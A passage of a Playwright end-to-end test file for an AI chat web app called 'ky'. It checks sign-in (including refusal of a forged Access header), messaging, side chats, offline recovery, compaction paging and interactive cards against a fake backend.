import { expect, type Frame, type Locator, type Page, test, type WebSocketRoute } from "@playwright/test";
import type { JsonValue } from "@earendil-works/pi-ai";
import { readFile } from "node:fs/promises";
import { createServer } from "node:http";
import { type Static, Type } from "typebox";
import { Value } from "typebox/value";
import { decodeServerFrame, parsed } from "../../src/tests/frames.ts";
import { aDevice, openPush } from "../../src/tests/push-device.ts";
import { ANTHROPIC_KEY } from "../fakes/vendors.ts";
import { machine as pairable } from "../harness/runner.ts";
import { accessCookie } from "../../src/tests/fake-access.ts";
import { freePort, REPO } from "../harness/stack.ts";
import { FIRST_FRAME_MS, GRACE_MS, PROBE_AFTER_SEND_MS, QUIET_MS, REPLY_MS, UNREACHABLE_AFTER_MS } from "../../src/connection.ts";

/**
 * One check per local web feature in FEATURES.md, through the real app in
 * Chromium. The stack's models are Workers AI's behind a fake AI binding
 * (src/tests/stack.ts): they echo, and `spawn`, `machine@webmac`, `gate` and `tool` prompts call
 * tools. The machine `webmac` is a real runner with the fake claude.
 */

/** A 1x1 PNG. */
const PIXEL = Buffer.from(
  "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYAAAAAYAAjCB0C8AAAAASUVORK5CYII=",
  "base64"
);

/** Sign the browser in to the stack's fake Access, as Access's login leaves it: with its cookie. */
async function signIn(page: Page): Promise<void> {
  await page.context().addCookies([await accessCookie(process.env.KY_STACK_URL!)]);
}

/** What the Worker answers a request Access didn't sign in. */
const REFUSED = "Sign in to ky through Cloudflare Access.";

const composer = (page: Page) => page.getByRole("textbox", { name: "Message" });

const panel = (page: Page) => page.getByRole("complementary", { name: "Activity and settings" });

/** Opens the Skills page from the sidebar: the list on the left, the picked skill read on the right. */
const skillsPage = async (page: Page) => {
  await page.getByRole("navigation", { name: "Chats" }).getByRole("button", { name: "Skills" }).click();

  return page.getByRole("region", { name: "Skills" });
};

const chat = (page: Page) => page.getByRole("region", { name: "Chat" });

/** Activity's page of every routine, opened from the next run, or from Nothing more today. */
async function openRoutines(page: Page): Promise<void> {
  await panel(page).getByRole("tab", { name: "Activity" }).click();
  await panel(page).getByRole("region", { name: "Today" }).getByRole("button", { name: /^Next |Next, at |^Nothing more today/ }).click();
}

/** Activity's Earlier, with today's tasks open. */
async function openEarlier(page: Page): Promise<Locator> {
  await panel(page).getByRole("tab", { name: "Activity" }).click();
  await panel(page).getByRole("region", { name: "Today" }).getByRole("button", { name: /^Earlier/ }).click();
  const earlier = panel(page).getByRole("region", { name: "Earlier" });
  await earlier.getByRole("button", { name: /^Today \d/ }).click();

  return earlier;
}

/** Where to save screenshots for a PR, when set. */
const SHOTS = process.env.KY_SHOTS;

async function open(page: Page, path = "/"): Promise<void> {
  await signIn(page);
  await page.goto(path);
  await expect(page.getByRole("button", { name: /^ky: Connected/ })).toBeVisible();
}

async function send(page: Page, text: string): Promise<void> {
  await composer(page).fill(text);
  await composer(page).press("Enter");
}

/** The stack's fake Executor (src/tests/stack.ts): its address, and the token it takes. */
const EXECUTOR = { url: "https://executor.test/mcp", token: "ky-stack-executor" };

/** Open Settings at its first page, then the rows that lead to a page, in order: `settings(page, "Models", "Worker")`. */
async function settings(page: Page, ...rows: string[]): Promise<void> {
  await panel(page).getByRole("tab", { name: "Settings" }).click();
  const back = panel(page).locator(".page-back");

  while (await back.isVisible()) await back.click();

  for (const row of rows) {
    const link = panel(page).getByRole("button", { name: new RegExp(`^${row}`) }).first();
    // Peers, Mail and Self-edits sit behind More on the first page.
    const more = panel(page).getByRole("button", { name: /^More/, expanded: false });

    if (!(await link.isVisible()) && (await more.isVisible())) await more.click();
    await link.click();
  }
}

/** Connect Executor in Settings › Tools, unless it is connected already. */
async function connectExecutor(page: Page): Promise<void> {
  await settings(page, "Tools");
  const form = panel(page).getByRole("form", { name: "Connect Executor" });
  // Connected, Executor is a row naming its host that opens its own page.
  const connected = panel(page).locator("#settings-executor").getByRole("button", { name: new RegExp(`^${new URL(EXECUTOR.url).host}.*Connected`) });
  await expect(form.or(connected)).toBeVisible();

  if (await form.isVisible()) {
    await form.getByLabel("Executor URL").fill(EXECUTOR.url);
    await form.getByLabel("Executor token").fill(EXECUTOR.token);
    await form.getByRole("button", { name: "Test and connect" }).click();
  }

  await expect(connected).toBeVisible();
}

/** Open every gate tool started so far (src/tests/stack.ts). */
async function release(page: Page): Promise<void> {
  const response = await page.request.post("/test/release");
  expect(response.status()).toBe(204);
}

/** Let one of the stack's fake providers answer, or refuse every request (src/tests/stack.ts). */
async function provider(page: Page, id: "workers-ai" | "opencode-go" | "anthropic", up: boolean): Promise<void> {
  await signIn(page);
  const response = await page.request.post(`/test/provider?id=${id}&up=${up ? "1" : "0"}`);
  expect(response.status()).toBe(204);
}

/** Add the fake Anthropic key in Settings › Providers, as the user does. */
async function addAnthropicKey(page: Page): Promise<void> {
  await settings(page, "Providers");
  const providers = panel(page).locator(".group").filter({ hasText: "Providers" });
  await providers.getByRole("combobox", { name: "Vendor" }).selectOption({ label: "Anthropic" });
  await providers.getByRole("textbox", { name: "API key", exact: true }).fill(ANTHROPIC_KEY);
  await providers.getByRole("button", { name: "Test and save" }).click();
  await expect(providers.getByRole("listitem").filter({ hasText: "Anthropic" })).toContainText(/\d+ models/);
  await settings(page);
}

/** Remove the Anthropic key, so the other tests run on Workers AI alone. */
async function removeAnthropicKey(page: Page): Promise<void> {
  await settings(page, "Providers");
  const providers = panel(page).locator(".group").filter({ hasText: "Providers" });
  await providers.getByRole("button", { name: "Remove the Anthropic key" }).click();
  await expect(providers.getByRole("listitem").filter({ hasText: "Anthropic" })).toHaveCount(0);
  await settings(page);
}

/** Pick a purpose's model in Settings, by the purpose's label and the model's radio. */
/** Chooses what to add from the "+" in a Settings page's head. */
async function addFrom(page: Page, plus: string, choice: string): Promise<void> {
  await panel(page).getByRole("button", { name: plus, exact: true }).click();
  await panel(page).getByRole("menu", { name: plus }).getByRole("menuitem", { name: choice }).click();
}

async function pick(page: Page, purpose: string, model: RegExp): Promise<void> {
  await settings(page, "Models", purpose);
  const radio = panel(page).getByRole("radiogroup", { name: `${purpose} model` }).getByRole("radio", { name: model });
  await radio.click();
  await expect(radio).toHaveAttribute("aria-checked", "true");
  await settings(page);
}

/** A submit as the page sends it: the message, and how long it waited on the device, if it says. */
const Submit = Type.Object({ type: Type.Literal("submit"), id: Type.String(), operationId: Type.String(), input: Type.Unknown(), waited: Type.Optional(Type.Number()) });

type SubmitFrame = Static<typeof Submit>;

const Watching = Type.Object({ type: Type.Literal("watching"), watching: Type.Boolean() });

/** One socket the page opened: the session it asked for, the submits it sent, whether it said the user is looking, and the answers it got. */
type Connection = {
  session: string | null;
  submits: string[];
  /** The submits themselves, as sent. */
  frames: SubmitFrame[];
  watching: boolean[];
  results: Array<{ id: string; result: JsonValue }>;
  errors: string[];
  /** The liveness pings the page sent on it (src/connection.ts). */
  pings: number;
  /** When the page opened it. */
  at: number;
  /** Half-open: nothing gets through either way, and nothing closes. */
  frozen: boolean;
  route: WebSocketRoute;
};

/**
 * What the network does to the page's sockets:
 * - `loseSubmits`: lose the page's submits on the way in.
 * - `dropOnAnswer`: drop the socket just as a submit's answer comes back.
 * - `connect`: what a new socket meets. `refuse` closes it at once. `black-hole` accepts it, so the page
 *   sees it open, and never connects it to ky.
 * - `flapMs`: each socket that connects is closed this long after.
 * - `slowMs`: each frame, either way, arrives this much later, in order.
 * - `dropDown`: every other events frame on the way down is lost.
 */
type Faults = {
  loseSubmits: boolean;
  dropOnAnswer: boolean;
  connect: "refuse" | "black-hole" | null;
  flapMs: number;
  slowMs: number;
  dropDown: boolean;
};

/** Send in order, `slowMs` late: each frame keeps its place behind the one before it. */
function delayed(faults: Faults) {
  let last = 0;

  return (send: () => void) => {
    if (faults.slowMs === 0) return send();
    const at = Math.max(Date.now() + faults.slowMs, last);
    last = at;
    setTimeout(send, at - Date.now());
  };
}

/**
 * The network between the page and ky, seen frame by frame, with the faults
 * a bad network brings (Faults). `freeze(connection)` makes one half-open.
 */
async function network(page: Page) {
  const connections: Connection[] = [];
  const faults: Faults = { loseSubmits: false, dropOnAnswer: false, connect: null, flapMs: 0, slowMs: 0, dropDown: false };

  await page.routeWebSocket(/\/agents\/pi-agent\/me/, (route) => {
    const connection: Connection = {
      session: new URL(route.url()).searchParams.get("session"),
      submits: [],
      frames: [],
      watching: [],
      results: [],
      errors: [],
      pings: 0,
      at: Date.now(),
      frozen: false,
      route
    };

    connections.push(connection);

    const note = (message: string | Buffer) => {
      const value = parsed(String(message));
      const submit = Value.Check(Submit, value) ? value : undefined;

      if (submit) connection.submits.push(submit.operationId);

      if (submit) connection.frames.push(submit);

      if (Value.Check(Watching, value)) connection.watching.push(value.watching);

      if (String(message) === "ping") connection.pings++;

      return submit;
    };

    if (faults.connect === "refuse") {
      void route.close();

      return;
    }

    if (faults.connect === "black-hole") {
      route.onMessage(note);

      return;
    }

    const server = route.connectToServer();
    const up = delayed(faults);
    const down = delayed(faults);
    let events = 0;

    if (faults.flapMs > 0) setTimeout(() => void route.close().catch(() => {}), faults.flapMs);

    route.onMessage((message) => {
      const submit = note(message);

      if ((submit && faults.loseSubmits) || connection.frozen) return;

      up(() => !connection.frozen && server.send(message));
    });

    server.onMessage((message) => {
      if (connection.frozen) return;
      const answered = record(connection, String(message));

      if (answered !== undefined && faults.dropOnAnswer && connection.submits.includes(answered)) {
        faults.dropOnAnswer = false;
        void route.close();

        return;
      }

      if (faults.dropDown && decodeServerFrame(String(message))?.type === "events" && events++ % 2 === 1) return;

      down(() => !connection.frozen && route.send(message));
    });
  });

  /** Take ky out of reach: the open sockets close, and new ones are refused until `online`. */
  const offline = async () => {
    faults.connect = "refuse";

    for (const connection of connections) await connection.route.close().catch(() => {});
    await expect(page.getByRole("button", { name: /^ky: Connected/ })).toHaveCount(0);
  };

  const online = async () => {
    faults.connect = null;
    await expect(page.getByRole("button", { name: /^ky: Connected/ })).toBeVisible({ timeout: 30_000 });
  };

  /** Every submit the page sent, on every socket, by operation id. */
  const submitted = () => connections.flatMap((connection) => connection.frames);

  return { connections, faults, offline, online, submitted, freeze: (connection: Connection) => (connection.frozen = true) };
}

/** The pill, saying how ky is connected: "Connected", "Offline", "Can't reach ky"… */
const pill = (page: Page, label: string) => page.getByRole("button", { name: new RegExp(`^ky: ${label}`) });

/** A submit's answer when pi took the message, rather than dropping a copy it already had. */
const Accepted = Type.Object({ operationId: Type.String(), accepted: Type.Literal(true) });

/** The operation ids ky accepted across every socket: each message the user sent should be here once. */
function accepted(connections: readonly Connection[]): string[] {
  return connections.flatMap((connection) =>
    connection.results.flatMap(({ result }) => (Value.Check(Accepted, result) ? [result.operationId] : []))
  );
}

/** Send `text` and expect ky to take it once and the thread to show it, and its echo, once each. */
async function deliveredOnce(page: Page, connections: readonly Connection[], text: string): Promise<void> {
  await expect(page.getByText(`echo: ${text}`)).toBeVisible({ timeout: 30_000 });
  await expect(page.getByText(`echo: ${text}`)).toHaveCount(1);
  await expect(page.getByText(text, { exact: true })).toHaveCount(1);
  const ids = new Set(connections.flatMap((connection) => connection.submits));
  const taken = accepted(connections).filter((id) => ids.has(id));
  expect(taken.length, `ky accepted ${taken.join(", ")}`).toBe(new Set(taken).size);
}

/** Note a result or a refusal from ky on its connection; the id of the command a result answers. */
function record(connection: Connection, message: string): string | undefined {
  const frame = decodeServerFrame(message);

  if (frame?.type === "error" && frame.id !== undefined) connection.errors.push(frame.id);

  if (frame?.type !== "result") return undefined;
  connection.results.push({ id: frame.id, result: frame.result });

  return frame.id;
}

test("shows nothing of ky without Access's sign-in, even with a forged email header, but loads the manifest and icons", async ({ page }) => {
  const forged: Array<Record<string, string>> = [{}, { "Cf-Access-Authenticated-User-Email": "owner@ky.test" }];

  for (const headers of forged) {
    const response = await page.request.get("/", { headers, maxRedirects: 0 });
    expect(response.status()).toBe(401);
    expect(await response.text()).toBe(REFUSED);
  }

  await page.goto("/");
  await expect(page.getByText(REFUSED)).toBeVisible();
  await expect(composer(page)).toHaveCount(0);

  expect((await page.request.get("/manifest.webmanifest")).status()).toBe(200);
  expect((await page.request.get("/icons/icon-192.png")).headers()["content-type"]).toBe("image/png");
});

test("says Signed out when the socket drops after the sign-in lapses, keeps the draft, and Sign in goes to Access's sign-in", async ({ page }) => {
  const closers: Array<() => Promise<void>> = [];

  await page.routeWebSocket(/\/agents\/pi-agent\/me/, (socket) => {
    const server = socket.connectToServer();
    closers.push(() => socket.close());
    socket.onMessage((message) => server.send(message));
    server.onMessage((message) => socket.send(message));
  });

  await open(page);
  await composer(page).fill("a draft the sign-in mustn't eat");
  await page.context().clearCookies();
  await closers.at(-1)!();

  // Nothing reloads under the user: the pill says why, and the draft stays.
  await expect(page.getByRole("button", { name: /^ky: Signed out/ })).toBeVisible();
  await expect(composer(page)).toHaveValue("a draft the sign-in mustn't eat");

  await page.getByRole("button", { name: "Sign in", exact: true }).click();
  await expect(page.getByText(REFUSED)).toBeVisible();
});

// First, while the main chat is still empty.
test("walks a new ky through setup from the main chat's first-run cards", async ({ page }) => {
  await open(page);
  const cards = chat(page).getByRole("list", { name: "Set up ky" });
  await expect(cards).toBeVisible();
  await expect(chat(page).getByRole("button", { name: "What's connected" })).toHaveCount(0);

  await cards.getByRole("button", { name: /Add a machine/ }).click();
  await expect(panel(page).getByRole("tab", { name: "Settings" })).toHaveAttribute("aria-selected", "true");
  await expect(panel(page).locator("#settings-machines")).toBeInViewport();

  await cards.getByRole("button", { name: /Add Claude for machines/ }).click();
  await expect(panel(page).locator("#settings-subscriptions")).toBeInViewport();

  await cards.getByRole("button", { name: /Connect Executor/ }).click();
  const form = panel(page).getByRole("form", { name: "Connect Executor" });
  await expect(form).toBeInViewport();
  await form.getByLabel("Executor URL").fill(EXECUTOR.url);
  await form.getByLabel("Executor token").fill("not-the-token");
  await form.getByRole("button", { name: "Test and connect" }).click();
  await expect(panel(page).getByRole("alert")).toHaveText("Executor refused that token.");
  await connectExecutor(page);
  await expect(cards.getByRole("button", { name: /Connect Executor/ })).toHaveAttribute("data-done", "true");

  // Executor's row opens its page, where Edit changes the URL and keeps the token when it is left blank; Edit again puts it back.
  await panel(page).locator("#settings-executor").getByRole("button", { name: /Connected/ }).click();
  await expect(panel(page).getByRole("heading", { name: "Executor" })).toBeFocused();

  for (const url of [`${EXECUTOR.url}?elicitation_mode=browser`, EXECUTOR.url]) {
    await panel(page).locator("#settings-executor-page").getByRole("button", { name: "Edit" }).click();
    const edit = panel(page).getByRole("form", { name: "Edit Executor" });
    await expect(edit.getByLabel("Executor token")).toHaveValue("");
    await edit.getByLabel("Executor URL").fill(url);
    await edit.getByRole("button", { name: "Test and connect" }).click();
    await expect(panel(page).getByText(url, { exact: true })).toBeVisible();
  }

  await expect(chat(page).getByRole("button", { name: "What's connected" })).toBeVisible();

  await cards.getByRole("button", { name: /Tell ky who you are/ }).click();
  await expect(chat(page).getByText(/^Interview me so you know who I am/).first()).toBeVisible();
});

test("streams the answer to a message", async ({ page }) => {
  await open(page);
  await send(page, "hello from the browser");
  await expect(page.getByText("echo: hello from the browser")).toBeVisible();
});

test("opens the composer into a card as typed text wraps, and back to the pill once it fits, without looping", async ({ page }) => {
  const errors: string[] = [];

  page.on("pageerror", (error) => errors.push(error.message));
  await open(page);
  const box = composer(page);
  const card = page.locator(".composer");

  // Typed a key at a time, as a person does: the line crosses the pill's edge on some keystroke, where pill and card
  // once measured the text against different padding and flipped each other until React gave up.
  await box.click();
  await page.keyboard.type("a message long enough to wrap the pill on every width this test runs at, and a little more", { delay: 5 });
  await expect(card).toHaveAttribute("data-open", "true");
  await box.fill("short");
  await expect(card).toHaveAttribute("data-open", "false");
  expect(errors).toEqual([]);
});

test("pages back past a compaction to the chat's first message, under a divider that opens to the summary", async ({ page }) => {
  await open(page);
  await page.getByRole("navigation", { name: "Chats" }).getByRole("button", { name: "New side chat" }).click();
  await expect(page).toHaveURL(/\?session=/);
  const session = new URL(page.url()).searchParams.get("session") ?? "";

  for (let n = 1; n <= 14; n++) {
    await send(page, `note ${n}`);
    await expect(chat(page).getByText(`echo: note ${n}`, { exact: true })).toBeVisible();
  }

  expect((await page.request.post(`/test/compact?keep=2&session=${session}`)).status()).toBe(204);
  await page.reload();
  await expect(page.getByRole("button", { name: /^ky: Connected/ })).toBeVisible();

  // The model reads the summary and the last two turns; the chat shows a divider there, and the rest folded above it.
  const divider = chat(page).getByRole("button", { name: "ky summarized the chat above" });
  await expect(divider).toBeVisible();
  await expect(chat(page).getByText("echo: note 13", { exact: true })).toBeVisible();
  await expect(chat(page).getByText("echo: note 12", { exact: true })).toBeHidden();
  await divider.click();
  await expect(chat(page).getByText("The user sent numbered test messages.")).toBeVisible();

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/earlier-divider.png` });

  // Each tap goes on back, fetching the chat before the compaction once nothing is folded here, until its start.
  const earlier = chat(page).getByRole("button", { name: /earlier turns?/i });

  while (await earlier.isVisible()) {
    await earlier.click();
    // It goes once the chat's start is here; until then it waits out each page.
    await expect.poll(async () => !(await earlier.isVisible()) || (await earlier.getAttribute("aria-busy")) !== "true").toBe(true);
  }

  await expect(chat(page).getByText("echo: note 1", { exact: true })).toBeVisible();
  await expect(chat(page).getByText("note 1", { exact: true })).toHaveCount(1);
  await chat(page).getByText("echo: note 1", { exact: true }).scrollIntoViewIfNeeded();

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/earlier-start.png` });

  // Scrolling, not a tap, also goes back: a fresh load folds again, and wheeling up to the fold unfolds it.
  await page.reload();
  await expect(divider).toBeVisible();
  await chat(page).hover();

  for (let tries = 0; tries < 20 && !(await chat(page).getByText("echo: note 1", { exact: true }).isVisible()); tries++) {
    await page.mouse.wheel(0, -4000);
    await page.waitForTimeout(500);
  }

  await expect(chat(page).getByText("echo: note 1", { exact: true })).toBeVisible();
});

test("draws a mermaid fence in ky's answer as a diagram, and one pele can't read as its code", async ({ page }) => {
  await open(page);
  await send(page, "reply: The plan:\n\n```mermaid\nflowchart LR\n  Ask --> Draft --> Ship\n```");

  const diagram = chat(page).getByRole("img", { name: "Diagram" });
  await expect(diagram.locator("svg")).toBeVisible();
  await expect(diagram.getByText("Draft")).toBeVisible();
  await expect(chat(page).locator("pre").filter({ hasText: "flowchart LR" })).toHaveCount(0);

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/diagram.png` });

  await send(page, "reply: Broken:\n\n```mermaid\nflowchart LR\n  A -->\n```");
  await expect(chat(page).getByText("Broken:")).toBeVisible();
  await expect(chat(page).locator("pre").filter({ hasText: "A -->" })).toBeVisible();
});

test("previews bloubs in the chat, saves one as ky's avatar, and it answers a poke", async ({ page }) => {
  await open(page);
  const pip = { name: "Pip", body: { w: 108, h: 108, corner: 54, color: "#3d8bff" }, eyes: { count: 2, size: 15 }, top: { kind: "leaf", color: "#3cc46a" }, cheeks: true, feet: true };
  const tok = { name: "Tok", body: { w: 104, h: 112, corner: 18, color: "#a78bfa" }, eyes: { count: 1, size: 22 }, top: { kind: "antenna", color: "#ffd166" }, cheeks: false, feet: true };
  await send(page, `tool avatar ${JSON.stringify({ action: "preview", specs: [pip, tok] })}`);
  await expect(page.getByRole("img", { name: "Pip" })).toBeVisible();
  await expect(page.getByRole("img", { name: "Tok" })).toBeVisible();
  await page.screenshot({ path: "test-results/web/bloubs-preview.png" });

  await send(page, `tool avatar ${JSON.stringify({ action: "set", for: "ky", spec: pip })}`);
  await expect(page.getByText("Saved as ky's avatar.")).toBeVisible();
  // ky's avatar in the top bar, not the preview of it up the chat.
  const avatar = page.getByRole("button", { name: /^ky: Connected/ }).getByRole("img", { name: "ky", exact: true });
  await avatar.hover();
  await avatar.click();
  await expect(avatar.locator(`path[fill="#ff5d8f"]`)).not.toHaveCount(0);
  await page.screenshot({ path: "test-results/web/bloubs-saved.png" });

  // Shared stack: put ky back as it was.
  await send(page, `tool avatar ${JSON.stringify({ action: "clear", for: "ky" })}`);
  await expect(page.getByText("ky looks as before again.")).toBeVisible();
});

test("steers a running turn with a message sent while it works", async ({ page }) => {
  await open(page);
  await send(page, "gate");
  await expect(composer(page)).toHaveAttribute("placeholder", "Steer the running turn");

  await send(page, "steer in the browser");
  await release(page);
  await expect(page.getByText("echo: steer in the browser")).toBeVisible();
});

test("stops a running turn", async ({ page }) => {
  await open(page);
  await send(page, "gate");
  await page.getByRole("button", { name: "Stop", exact: true }).click();
  await expect(composer(page)).toHaveAttribute("placeholder", "Message ky");
  await release(page);
});

test("brings back what was sent with ↑ in an empty composer, and ↓ returns to empty", async ({ page }) => {
  await open(page);
  const chats = page.getByRole("navigation", { name: "Chats" });
  await chats.getByRole("button", { name: "New side chat" }).click();
  await expect(page.getByRole("heading", { name: "A side chat" })).toBeVisible();
  await send(page, "first thing I said");
  await expect(page.getByText("echo: first thing I said")).toBeVisible();
  await send(page, "second thing I said");
  await expect(page.getByText("echo: second thing I said")).toBeVisible();

  await composer(page).press("ArrowUp");
  await expect(composer(page)).toHaveValue("second thing I said");
  await composer(page).press("ArrowUp");
  await expect(composer(page)).toHaveValue("first thing I said");
  await composer(page).press("ArrowDown");
  await expect(composer(page)).toHaveValue("second thing I said");
  await composer(page).press("ArrowDown");
  await expect(composer(page)).toHaveValue("");

  // A draft keeps ↑ for moving the caret.
  await composer(page).fill("a draft");
  await composer(page).press("ArrowUp");
  await expect(composer(page)).toHaveValue("a draft");
});

test("offers a way back to the latest message once the user scrolls up, and glides there", async ({ page }) => {
  await page.setViewportSize({ width: 1280, height: 560 });
  await open(page);
  const chats = page.getByRole("navigation", { name: "Chats" });
  await chats.getByRole("button", { name: "New side chat" }).click();
  await expect(page.getByRole("heading", { name: "A side chat" })).toBeVisible();
  await send(page, `reply: ${Array.from({ length: 40 }, (_, line) => `Line ${line + 1}`).join("\n\n")}`);
  await expect(page.getByText("Line 40", { exact: true })).toBeVisible();

  const latest = page.getByRole("button", { name: "Jump to latest" });
  await expect(latest).toBeHidden();

  await page.locator(".thread").evaluate((thread) => thread.scrollTo({ top: 0 }));
  await expect(latest).toBeVisible();
  await latest.click();
  await expect(page.getByText("Line 40", { exact: true })).toBeInViewport();
  await expect(latest).toBeHidden();
});

test("starts a side chat, names it from its first message, and goes back to the main chat", async ({ page }) => {
  await open(page);
  const chats = page.getByRole("navigation", { name: "Chats" });
  await chats.getByRole("button", { name: "New side chat" }).click();
  await expect(page).toHaveURL(/\?session=/);
  await expect(page.getByRole("heading", { name: "A side chat" })).toBeVisible();

  await send(page, "Plan a trip to Lisbon");
  await expect(page.getByText("echo: Plan a trip to Lisbon")).toBeVisible();
  await expect(chats.getByRole("button", { name: /^Named: Plan a trip to Lisbon/ })).toBeVisible();

  await chats.getByRole("button", { name: "Main chat" }).click();
  await expect(page).toHaveURL(/\/$/);
  await expect(page.getByText("echo: Plan a trip to Lisbon")).toBeHidden();

  await chats.getByRole("button", { name: /^Named: Plan a trip to Lisbon/ }).click();
  await expect(page.getByText("echo: Plan a trip to Lisbon")).toBeVisible();
});

test("the main chat opens a side chat, steers it, and the side chat shows the main chat's messages as from it, not the user", async ({ page }) => {
  await open(page);
  const chats = page.getByRole("navigation", { name: "Chats" });
  await send(page, `tool chats ${JSON.stringify({ action: "create", title: "Lisbon trains", message: "reply: Trains to Lisbon leave at 9." })}`);
  const said = chat(page).getByText(/^tool said: Opened chat (\d+); its agent answers there/);
  await expect(said).toBeVisible();
  const side = /Opened chat (\d+);/.exec((await said.textContent()) ?? "")![1]!;

  await send(page, `tool chats ${JSON.stringify({ action: "steer", chat: side, message: "reply: And back at 6." })}`);
  await expect(chat(page).getByText('tool said: Sent to "Lisbon trains"; its agent answers there, where the user reads it.')).toBeVisible();

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/chats-run-main.png` });

  await chats.getByRole("button", { name: /^Lisbon trains/ }).click();
  await expect(page).toHaveURL(new RegExp(`session=${side}`));
  await expect(chat(page).getByText("Trains to Lisbon leave at 9.", { exact: true })).toBeVisible();
  await expect(chat(page).getByText("And back at 6.", { exact: true })).toBeVisible();
  // Each message from the main chat reads as one quiet line from it, never as the user's bubble with its header.
  await expect(chat(page).getByRole("button", { name: /From\s*main chat/ })).toHaveCount(2);
  await expect(chat(page).getByText(/\[chat "main chat"/)).toHaveCount(0);

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/chats-run-side.png` });

  // The side chat the main chat opened finds every chat, but runs none of its own.
  await send(page, `tool chats ${JSON.stringify({ action: "inspect" })}`);
  await expect(chat(page).getByText(/^tool said: The user's chats:/)).toBeVisible();

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/chats-run-find.png` });

  await send(page, `tool chats ${JSON.stringify({ action: "create", message: "reply: Deeper." })}`);
  await expect(chat(page).getByText("tool said: Another chat opened this one, so this one runs none: answer here.")).toBeVisible();
});

test("says a side chat asked for offline didn't start, over a page and behind the phone's drawer too, and starts one once ky is back", async ({ page }) => {
  const net = await network(page);
  await open(page);
  const chats = page.getByRole("navigation", { name: "Chats" });
  const refused = page.getByRole("alert").filter({ hasText: "ky is offline, so that didn't go. Try again once it reconnects." });
  await chats.getByRole("button", { name: "Skills" }).click();
  await expect(page).toHaveURL(/skills=/);

  await net.offline();
  await chats.getByRole("button", { name: "New side chat" }).click();
  await expect(refused).toBeInViewport();
  await expect(page).toHaveURL(/\/$/);

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/side-chat-offline.png` });

  // On a phone the chats cover the chat: they step aside for the note.
  await page.setViewportSize({ width: 390, height: 844 });
  await page.keyboard.press("Escape");
  await page.getByRole("button", { name: "Chats", exact: true }).click();
  await chats.getByRole("button", { name: "New chat", exact: true }).click();
  await expect(chats).not.toBeInViewport();
  await expect(refused).toBeInViewport();

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/side-chat-offline-phone.png` });

  await page.setViewportSize({ width: 1280, height: 860 });
  await net.online();
  await expect(refused).toBeHidden();
  await chats.getByRole("button", { name: "New side chat" }).click();
  await expect(page).toHaveURL(/\?session=/);
  await expect(refused).toBeHidden();
});

test("a side chat renamed and archived offline is renamed and archived once ky is back", async ({ page }) => {
  const net = await network(page);
  await open(page);
  const chats = page.getByRole("navigation", { name: "Chats" });
  await chats.getByRole("button", { name: "New side chat" }).click();
  await expect(page).toHaveURL(/\?session=/);
  const name = `Errands ${crypto.randomUUID().slice(0, 8)}`;
  await send(page, name);
  await expect(chats.getByRole("button", { name: new RegExp(`^Named: ${name}`) })).toBeVisible();

  await net.offline();
  await chats.getByRole("button", { name: new RegExp(`^Rename Named: ${name}`) }).click();
  await chats.getByRole("textbox", { name: "Chat name" }).fill(`${name} renamed`);
  await page.keyboard.press("Enter");
  await chats.getByRole("button", { name: `Archive ${name} renamed` }).click();
  await expect(panel(page).getByRole("status").filter({ hasText: "2 changes wait" })).toBeVisible();

  await net.online();
  await expect(chats.getByRole("button", { name: `Archive ${name} renamed` })).toBeHidden();
  await page.reload();
  await chats.getByRole("button", { name: /^Archived/ }).click();
  await expect(chats.getByRole("button", { name: `Unarchive ${name} renamed` })).toBeVisible();
});

test("renames a side chat in the sidebar, and Escape keeps the old name", async ({ page }) => {
  await open(page);
  const chats = page.getByRole("navigation", { name: "Chats" });
  await chats.getByRole("button", { name: "New side chat" }).click();
  await expect(page).toHaveURL(/\?session=/);
  const name = `Errands ${crypto.randomUUID().slice(0, 8)}`;
  await send(page, name);
  await expect(page.getByText(`echo: ${name}`)).toBeVisible();

  await chats.getByRole("button", { name: new RegExp(`^Rename Named: ${name}`) }).click();
  await chats.getByRole("textbox", { name: "Chat name" }).fill(`${name} renamed`);
  await page.keyboard.press("Enter");
  await expect(chats.getByRole("button", { name: new RegExp(`^${name} renamed`) }).first()).toBeVisible();

  await chats.getByRole("button", { name: `Rename ${name} renamed` }).click();
  await chats.getByRole("textbox", { name: "Chat name" }).fill("not this");
  await page.keyboard.press("Escape");
  await expect(chats.getByRole("textbox", { name: "Chat name" })).toBeHidden();

  await page.reload();
  await expect(chats.getByRole("button", { name: new RegExp(`^${name} renamed`) }).first()).toBeVisible();
});

test("shows queued messages' words, and takes one back to edit or deletes it", async ({ page }) => {
  await open(page);
  const chats = page.getByRole("navigation", { name: "Chats" });
  await chats.getByRole("button", { name: "New side chat" }).click();
  await expect(page).toHaveURL(/\?session=/);
  await send(page, "gate");
  await expect(composer(page)).toHaveAttribute("placeholder", "Steer the running turn");

  await send(page, "first queued thing");
  await send(page, "second queued thing");
  const queue = page.getByRole("region", { name: "Queued messages" });
  await expect(queue.getByText("first queued thing")).toBeVisible();
  await expect(queue.getByText("second queued thing")).toBeVisible();

  await queue.getByRole("button", { name: "Delete queued message: first queued thing" }).click();
  await expect(queue.getByText("first queued thing")).toBeHidden();
  await queue.getByRole("button", { name: "Edit queued message: second queued thing" }).click();
  await expect(queue).toBeHidden();
  await expect(composer(page)).toHaveValue("second queued thing");

  await release(page);
  await expect(page.getByText("tool said: released")).toBeVisible();
  await expect(page.getByRole("region", { name: "Chat" }).getByText("first queued thing")).toBeHidden();
});

test("ky's card takes taps: the chosen options go as the user's next message, and the card keeps them", async ({ page }) => {
  await open(page);
  await page.getByRole("navigation", { name: "Chats" }).getByRole("button", { name: "New side chat" }).click();
  await expect(page).toHaveURL(/\?session=/);

  const ui = {
    title: "Subscriptions",
    wait: true,
    blocks: [
      { type: "text", text: "I found four senders you never open." },
      {
        type: "choice",
        label: "Which should I unsubscribe you from?",
        multiple: true,
        options: [{ label: "Lyft" }, { label: "Audible Canada", detail: "12 this month" }, { label: "Pinterest" }, { label: "Affirm" }]
      }
    ]
  };

  await send(page, `tool ui ${JSON.stringify(ui)}`);

  const card = chat(page).getByRole("region", { name: "Subscriptions" });
  await expect(card.getByText("Choose all that apply")).toBeVisible();
